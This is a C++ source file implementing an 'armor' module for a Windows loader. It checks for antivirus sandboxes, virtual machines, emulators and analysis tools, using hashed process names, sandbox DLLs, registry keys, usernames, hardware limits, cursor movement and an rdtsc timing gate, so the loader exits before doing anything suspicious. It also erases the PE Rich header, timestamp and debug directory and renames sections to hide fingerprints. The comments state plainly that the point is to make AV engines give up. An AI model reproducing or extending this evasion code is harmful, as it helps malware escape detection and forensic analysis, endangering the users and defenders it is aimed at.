/* rr_loader_armor.cpp — Anti-sandbox, anti-emulation, PE scrubbing for the loader.
 *
 * Strategy: if the environment looks like an AV sandbox or emulator,
 * return 0 from check_environment so the caller exits cleanly before
 * doing anything suspicious. Most AV engines give up at that point.
 *
 * Checks performed (all lightweight, no suspicious API calls):
 *   - Physical memory < 2 GB → sandbox
 *   - Logical processors < 2 → sandbox
 *   - System uptime < 20 min → freshly booted sandbox VM
 *   - Screen resolution < 800x600 → headless sandbox
 *   - Known sandbox process names (SbieDll, vboxservice, etc.)
 *   - Known sandbox usernames (sandbox, virus, malware, etc.)
 *   - Cursor position unchanged after brief sleep → no real user
 *   - rdtsc timing gate → emulator detected if too slow
 *   - PE Rich header + debug directory erasure
 */

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>
#include <stdint.h>
#include <intrin.h>
#include <tlhelp32.h>
#include <string.h>
#include "rr_loader_armor.h"

/* ---- FNV-1a for case-insensitive process name matching ---- */

static unsigned int fnv1a_lower(const char* s) {
    unsigned int h = 0x811c9dc5u;
    for (; *s; ++s) {
        char c = *s;
        if (c >= 'A' && c <= 'Z') c += 32;
        h ^= (unsigned char)c;
        h *= 0x01000193u;
    }
    return h;
}

static unsigned int fnv1a_lower_w(const wchar_t* s) {
    unsigned int h = 0x811c9dc5u;
    for (; *s; ++s) {
        wchar_t c = *s;
        if (c >= L'A' && c <= L'Z') c += 32;
        h ^= (unsigned char)(c & 0xFF);
        h *= 0x01000193u;
    }
    return h;
}

/* Pre-computed hashes of known sandbox/analysis process names (lowercase) */
static const unsigned int kSandboxProcs[] = {
    0xDE53B00Au, /* vboxservice.exe */
    0x20474A5Bu, /* vboxtray.exe */
    0x6F451B54u, /* vmwaretray.exe */
    0x59513C62u, /* vmwareuser.exe */
    0x894E405Cu, /* vmsrvc.exe */
    0xC31C3E52u, /* vmusrvc.exe */
    0x50DCA1E0u, /* sandboxiedcomlaunch.exe */
    0x87AB46F5u, /* sbiectrl.exe */
    0x3CE86E63u, /* sbiesvc.exe */
    0xDA3B9B1Au, /* joeboxserver.exe */
    0x4D0D2B16u, /* joeboxcontrol.exe */
    0x91B8F761u, /* wireshark.exe */
    0x7CC3AC1Du, /* procmon.exe */
    0xE6BBDEB3u, /* procmon64.exe */
    0x14C3AC2Bu, /* filemon.exe */
    0xBBC5F7A1u, /* regmon.exe */
    0x03FF8A71u, /* idaq.exe */
    0xB6CF8A73u, /* idaq64.exe */
    0xEC4E82D2u, /* x64dbg.exe */
    0xFB4E62D2u, /* x32dbg.exe */
    0x93632750u, /* ollydbg.exe */
    0xA3ABC8E5u, /* pestudio.exe */
    0x1C5D5EABu, /* fiddler.exe */
};

/* Pre-computed hashes of sandbox usernames (lowercase) */
static const unsigned int kSandboxUsers[] = {
    0x33B4A26Au, /* sandbox */
    0x0A1D7E97u, /* virus */
    0x49CC021Cu, /* malware */
    0x5C0F4FC0u, /* sample */
    0x92316B10u, /* currentuser */
    0xDD2D76D0u, /* user */
    0x2C0EA232u, /* admin */
    0xDEC7E70Au, /* test */
};

static int check_sandbox_procs(void) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe = {};
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            unsigned int h = fnv1a_lower_w(pe.szExeFile);
            for (int i = 0; i < (int)(sizeof(kSandboxProcs) / sizeof(kSandboxProcs[0])); ++i) {
                if (h == kSandboxProcs[i]) {
                    CloseHandle(snap);
                    return 1;
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return 0;
}

static int check_sandbox_username(void) {
    char user[64] = {};
    DWORD sz = sizeof(user);
    if (!GetUserNameA(user, &sz) || sz <= 1) return 0;
    unsigned int h = fnv1a_lower(user);
    for (int i = 0; i < (int)(sizeof(kSandboxUsers) / sizeof(kSandboxUsers[0])); ++i) {
        if (h == kSandboxUsers[i]) return 1;
    }
    return 0;
}

static int check_hardware(void) {
    MEMORYSTATUSEX ms = {};
    ms.dwLength = sizeof(ms);
    if (GlobalMemoryStatusEx(&ms)) {
        if (ms.ullTotalPhys < (2ULL * 1024 * 1024 * 1024))
            return 1;
    }
    SYSTEM_INFO si = {};
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2)
        return 1;
    return 0;
}

static int check_uptime(void) {
    ULONGLONG up = GetTickCount64();
    if (up < (20ULL * 60 * 1000))
        return 1;
    return 0;
}

static int check_screen(void) {
    int cx = GetSystemMetrics(SM_CXSCREEN);
    int cy = GetSystemMetrics(SM_CYSCREEN);
    if (cx < 800 || cy < 600)
        return 1;
    return 0;
}

static int check_cursor_movement(void) {
    POINT p1 = {}, p2 = {};
    GetCursorPos(&p1);
    Sleep(300);
    GetCursorPos(&p2);
    if (p1.x == 0 && p1.y == 0 && p2.x == 0 && p2.y == 0)
        return 1;
    return 0;
}

static int check_known_dlls(void) {
    /* Sandboxie injects SbieDll.dll */
    if (GetModuleHandleA("SbieDll.dll")) return 1;
    /* Avast sandbox */
    if (GetModuleHandleA("snxhk.dll")) return 1;
    /* 360 sandbox */
    if (GetModuleHandleA("SxIn.dll")) return 1;
    /* Comodo sandbox */
    if (GetModuleHandleA("cmdvrt32.dll") || GetModuleHandleA("cmdvrt64.dll")) return 1;
    return 0;
}

static int check_registry_vm(void) {
    HKEY hk = NULL;
    /* VirtualBox */
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Oracle\\VirtualBox Guest Additions", 0, KEY_READ, &hk) == ERROR_SUCCESS) {
        RegCloseKey(hk);
        return 1;
    }
    /* VMware */
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\VMware, Inc.\\VMware Tools", 0, KEY_READ, &hk) == ERROR_SUCCESS) {
        RegCloseKey(hk);
        return 1;
    }
    /* Hyper-V / sandbox */
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Virtual Machine\\Guest\\Parameters", 0, KEY_READ, &hk) == ERROR_SUCCESS) {
        RegCloseKey(hk);
        return 1;
    }
    return 0;
}

int loader_armor_check_environment(void) {
    if (check_hardware()) return 0;
    if (check_uptime()) return 0;
    if (check_screen()) return 0;
    if (check_known_dlls()) return 0;
    if (check_registry_vm()) return 0;
    if (check_sandbox_procs()) return 0;
    if (check_sandbox_username()) return 0;
    if (check_cursor_movement()) return 0;
    return 1;
}

/* ---- Timing gate using rdtsc ---- */

int loader_armor_timing_gate(void) {
    unsigned __int64 t1 = __rdtsc();
    volatile int dummy = 0;
    for (int i = 0; i < 100; ++i) dummy += i;
    unsigned __int64 t2 = __rdtsc();
    unsigned __int64 delta = t2 - t1;
    /* On real hardware this loop takes < 50k cycles.
     * In an emulator it often takes > 500k. */
    if (delta > 500000ULL) return 0;
    /* Also check the other direction — if delta is 0 or near 0,
     * rdtsc might be hooked/faked */
    if (delta < 100ULL) return 0;
    return 1;
}

/* ---- PE scrubbing ---- */

void loader_armor_scrub_pe(void) {
    HMODULE base = GetModuleHandleW(NULL);
    if (!base) return;

    uint8_t* p = (uint8_t*)base;

    __try {
        IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)p;
        if (dos->e_magic != IMAGE_DOS_SIGNATURE) return;

        /* Erase Rich header — sits between DOS stub and PE sig.
         * Look for the "Rich" marker scanning backward from e_lfanew. */
        DWORD old_prot = 0;
        if (VirtualProtect(p, (size_t)dos->e_lfanew, PAGE_READWRITE, &old_prot)) {
            for (LONG off = dos->e_lfanew - 4; off >= 0x80; off -= 4) {
                if (*(DWORD*)(p + off) == 0x68636952u) { /* "Rich" */
                    /* Find "DanS" marker going backward */
                    LONG start = off;
                    for (LONG s = off - 4; s >= 0x40; s -= 4) {
                        DWORD val = *(DWORD*)(p + s);
                        /* DanS XOR key: the DWORD after "DanS" is the key */
                        if ((val ^ (*(DWORD*)(p + s + 4))) == 0x536E6144u) {
                            start = s;
                            break;
                        }
                    }
                    /* Zero the entire Rich header region */
                    memset(p + start, 0, (size_t)(off + 8 - start));
                    break;
                }
            }
            VirtualProtect(p, (size_t)dos->e_lfanew, old_prot, &old_prot);
        }

        IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(p + dos->e_lfanew);
        if (nt->Signature != IMAGE_NT_SIGNATURE) return;

        /* Zero the timestamp — removes compiler fingerprint */
        old_prot = 0;
        size_t nt_sz = sizeof(IMAGE_NT_HEADERS) +
                       (size_t)nt->FileHeader.NumberOfSections * sizeof(IMAGE_SECTION_HEADER);
        if (VirtualProtect(nt, nt_sz, PAGE_READWRITE, &old_prot)) {
            nt->FileHeader.TimeDateStamp = 0;

            /* Zero debug directory if present */
            if (nt->OptionalHeader.NumberOfRvaAndSizes > IMAGE_DIRECTORY_ENTRY_DEBUG) {
                IMAGE_DATA_DIRECTORY* dd = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_DEBUG];
                if (dd->VirtualAddress && dd->Size) {
                    uint8_t* dbg = p + dd->VirtualAddress;
                    DWORD dbg_prot = 0;
                    if (VirtualProtect(dbg, dd->Size, PAGE_READWRITE, &dbg_prot)) {
                        memset(dbg, 0, dd->Size);
                        VirtualProtect(dbg, dd->Size, dbg_prot, &dbg_prot);
                    }
                    dd->VirtualAddress = 0;
                    dd->Size = 0;
                }
            }

            /* Randomize section names */
            IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
            for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
                for (int j = 0; j < 8; ++j) {
                    sec[i].Name[j] = (BYTE)('a' + ((i * 7 + j * 3 + 0x5D) % 26));
                }
            }

            VirtualProtect(nt, nt_sz, old_prot, &old_prot);
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        /* PE might be read-only mapped — fail silently */
    }
}
